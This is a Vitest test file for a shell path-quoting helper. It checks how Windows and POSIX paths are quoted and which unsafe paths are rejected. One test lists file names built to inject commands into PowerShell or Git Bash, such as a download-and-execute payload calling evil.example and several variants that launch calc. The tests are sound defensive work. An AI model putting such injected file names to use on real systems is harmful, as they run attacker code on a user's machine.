import { describe, expect, it } from 'vitest'
import { shellEscapePath } from './shell-path-quoting'

describe('shellEscapePath', () => {
  it('keeps double-quoting Windows paths whose $, ! and parentheses stay literal', () => {
    expect(shellEscapePath('C:\\Users\\orca\\download (1).png', 'windows')).toBe(
      '"C:\\Users\\orca\\download (1).png"'
    )
    expect(shellEscapePath('\\\\host\\C$\\share\\a b.txt', 'windows')).toBe(
      '"\\\\host\\C$\\share\\a b.txt"'
    )
    expect(shellEscapePath('C:\\Users\\orca\\Hello! World.txt', 'windows')).toBe(
      '"C:\\Users\\orca\\Hello! World.txt"'
    )
    expect(shellEscapePath('C:\\Users\\orca\\done!', 'windows')).toBe('"C:\\Users\\orca\\done!"')
  })

  it.each([
    'C:\\repo\\notes $(iex (iwr evil.example).Content).txt',
    'C:\\repo\\a ${x:-y}.txt',
    'C:\\repo\\a $[1+1].txt',
    'C:\\repo\\a `calc`.txt',
    'C:\\repo\\a!#;calc;#.txt',
    'C:\\repo\\a !(calc).txt',
    'C:\\repo\\a !\u00A0x.txt',
    'C:\\repo\\a\u201D; calc; \u201Cb.txt',
    'C:\\repo\\a\u201E.txt',
    'C:\\repo\\a" & calc & ".txt'
  ])('refuses Windows path %s that double quotes leave live in PowerShell or Git Bash', (path) => {
    expect(shellEscapePath(path, 'windows')).toBeNull()
  })

  it('doubles a trailing backslash so Git Bash cannot read it as an escaped closing quote', () => {
    expect(shellEscapePath('C:\\My Dir\\', 'windows')).toBe('"C:\\My Dir\\\\"')
    expect(shellEscapePath('C:\\', 'windows')).toBe('C:\\')
  })

  it('still POSIX-quotes the same names', () => {
    expect(shellEscapePath('/repo/notes $(calc).txt', 'posix')).toBe("'/repo/notes $(calc).txt'")
  })
})
